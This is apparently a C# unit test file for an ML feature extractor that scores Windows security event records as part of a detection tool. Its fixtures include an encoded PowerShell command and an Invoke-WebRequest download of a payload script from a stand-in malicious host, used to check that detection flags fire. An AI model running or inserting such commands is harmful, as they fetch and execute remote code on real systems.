using System;
using System.Collections.Generic;
using FluentAssertions;
using Solo.Core.Ml;
using Solo.Core.Models;
using Xunit;

namespace Solo.Core.Tests.Ml;

public class MlFeatureExtractorTests
{
    private static EvtxEventRecord BuildRecord(
        Dictionary<string, string?> data,
        DateTimeOffset? ts = null,
        int eventId = 4625,
        string? computer = "WORKSTATION-1",
        string? provider = "Microsoft-Windows-Security-Auditing")
    {
        return new EvtxEventRecord(
            RecordId: 1,
            EventId: eventId,
            TimeCreated: ts ?? new DateTimeOffset(2025, 1, 6, 12, 0, 0, TimeSpan.Zero), // Monday noon
            Computer: computer,
            UserName: null,
            Channel: "Security",
            Provider: provider,
            Level: 0,
            EventData: data,
            RawXml: "<EventData/>");
    }

    [Fact]
    public void Extract_Returns24Features()
    {
        var ext = new MlFeatureExtractor();
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal));

        var features = ext.Extract(rec);

        features.Should().HaveCount(24);
        ext.FeatureCount.Should().Be(24);
        ext.FeatureNames.Should().HaveCount(24);
    }

    [Fact]
    public void Extract_AllNumericFields_AreFloat()
    {
        var ext = new MlFeatureExtractor();
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal)
        {
            ["ProcessId"] = "1234",
            ["ParentProcessId"] = "789",
            ["LogonType"] = "3",
            ["SourcePort"] = "443",
            ["DestinationPort"] = "8080",
        }, eventId: 4624);

        var f = ext.Extract(rec);

        // Layout: [EventID, ProcessId, ParentProcessId, LogonType, SourcePort, DestinationPort, ...]
        f[0].Should().Be(4624f);
        f[1].Should().Be(1234f);
        f[2].Should().Be(789f);
        f[3].Should().Be(3f);
        f[4].Should().Be(443f);
        f[5].Should().Be(8080f);
    }

    [Fact]
    public void Extract_NonNumericFields_FallBackToZero()
    {
        var ext = new MlFeatureExtractor();
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal)
        {
            ["ProcessId"] = "not-a-number",
            ["LogonType"] = "",
        });

        var f = ext.Extract(rec);

        f[1].Should().Be(0f); // ProcessId
        f[3].Should().Be(0f); // LogonType
    }

    [Fact]
    public void Extract_PowerShellImage_FlagsSuspiciousProcess()
    {
        var ext = new MlFeatureExtractor();
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal)
        {
            ["Image"] = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        });

        var f = ext.Extract(rec);

        // is_suspicious_process is index 16 (after 6 numeric + 7 freq + 3 binaries before it).
        f[16].Should().Be(1.0f);
    }

    [Fact]
    public void Extract_BenignImage_DoesNotFlagSuspiciousProcess()
    {
        var ext = new MlFeatureExtractor();
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal)
        {
            ["Image"] = @"C:\Program Files\Notepad++\notepad++.exe",
        });

        var f = ext.Extract(rec);

        f[16].Should().Be(0.0f);
    }

    [Fact]
    public void Extract_RemoteLogonType3_FlagsRemoteLogon()
    {
        var ext = new MlFeatureExtractor();
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal)
        {
            ["LogonType"] = "3",
        });

        var f = ext.Extract(rec);

        // is_remote_logon is index 15 (6 numeric + 7 freq + is_system + is_admin).
        f[15].Should().Be(1.0f);
    }

    [Fact]
    public void Extract_SystemSid_FlagsIsSystem()
    {
        var ext = new MlFeatureExtractor();
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal)
        {
            ["SubjectUserSid"] = "S-1-5-18",
        });

        var f = ext.Extract(rec);

        f[13].Should().Be(1.0f); // is_system
        f[14].Should().Be(0.0f); // is_admin
    }

    [Fact]
    public void Extract_EncodedPowerShellCommand_FlagsHasEncodedCmd()
    {
        var ext = new MlFeatureExtractor();
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal)
        {
            ["CommandLine"] = "powershell.exe -enc SQBFAFgAIAA=",
        });

        var f = ext.Extract(rec);

        // cmdline_length=index 17, has_encoded_cmd=18, has_download=19, has_execution=20
        f[17].Should().BeGreaterThan(0f);  // length recorded
        f[17].Should().BeLessOrEqualTo(1000f); // and capped
        f[18].Should().Be(1.0f); // has_encoded_cmd ("-enc" present)
    }

    [Fact]
    public void Extract_DownloadCommand_FlagsHasDownload()
    {
        var ext = new MlFeatureExtractor();
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal)
        {
            ["CommandLine"] = "Invoke-WebRequest http://malicious.example/payload.ps1",
        });

        var f = ext.Extract(rec);

        f[19].Should().Be(1.0f); // has_download (Invoke-WebRequest matches)
    }

    [Fact]
    public void Extract_OffHours_FlagsCorrectly()
    {
        var ext = new MlFeatureExtractor();
        // Saturday at 22:00 UTC -> off-hours by both rules.
        var ts = new DateTimeOffset(2025, 1, 11, 22, 0, 0, TimeSpan.Zero);
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal), ts);

        var f = ext.Extract(rec);

        // hour=index 21, day_of_week=22, is_off_hours=23
        f[21].Should().Be(22f);
        f[23].Should().Be(1.0f);
    }

    [Fact]
    public void Extract_WeekdayBusinessHours_NotOffHours()
    {
        var ext = new MlFeatureExtractor();
        // Wednesday at 14:00 UTC -> normal business hours.
        var ts = new DateTimeOffset(2025, 1, 8, 14, 0, 0, TimeSpan.Zero);
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal), ts);

        var f = ext.Extract(rec);

        f[21].Should().Be(14f); // hour
        f[22].Should().Be(2f);  // weekday=2 (Wed in python: Mon=0, Tue=1, Wed=2)
        f[23].Should().Be(0.0f); // not off-hours
    }

    [Fact]
    public void Extract_SundayPythonWeekday_Is6()
    {
        var ext = new MlFeatureExtractor();
        // Sunday at 12:00 UTC -> Python weekday=6, is_off_hours=1 (weekend).
        var ts = new DateTimeOffset(2025, 1, 12, 12, 0, 0, TimeSpan.Zero);
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal), ts);

        var f = ext.Extract(rec);

        f[22].Should().Be(6f);
        f[23].Should().Be(1.0f);
    }

    [Fact]
    public void Extract_FrequencyScores_AreInUnitInterval()
    {
        var ext = new MlFeatureExtractor();
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal)
        {
            ["Computer"] = "DC01",
            ["ProviderName"] = "Microsoft-Windows-Sysmon",
            ["ProcessName"] = "explorer.exe",
            ["SubjectUserName"] = "alice",
            ["TargetUserName"] = "bob",
            ["LogonProcessName"] = "Advapi",
            ["AuthenticationPackageName"] = "NTLM",
        });

        var f = ext.Extract(rec);

        // Indices 6..12 are the 7 frequency-encoded columns.
        for (var i = 6; i < 13; i++)
        {
            f[i].Should().BeInRange(0.0f, 1.0f);
        }
    }

    [Fact]
    public void Extract_CmdlineLength_CapsAt1000()
    {
        var ext = new MlFeatureExtractor();
        var huge = new string('a', 5000);
        var rec = BuildRecord(new Dictionary<string, string?>(StringComparer.Ordinal)
        {
            ["CommandLine"] = huge,
        });

        var f = ext.Extract(rec);

        f[17].Should().Be(1000.0f); // capped
    }

    [Fact]
    public void FrequencyScore_UnknownReturnsZero()
    {
        MlFeatureExtractor.FrequencyScore("UNKNOWN").Should().Be(0.0f);
        MlFeatureExtractor.FrequencyScore(string.Empty).Should().Be(0.0f);
    }
}
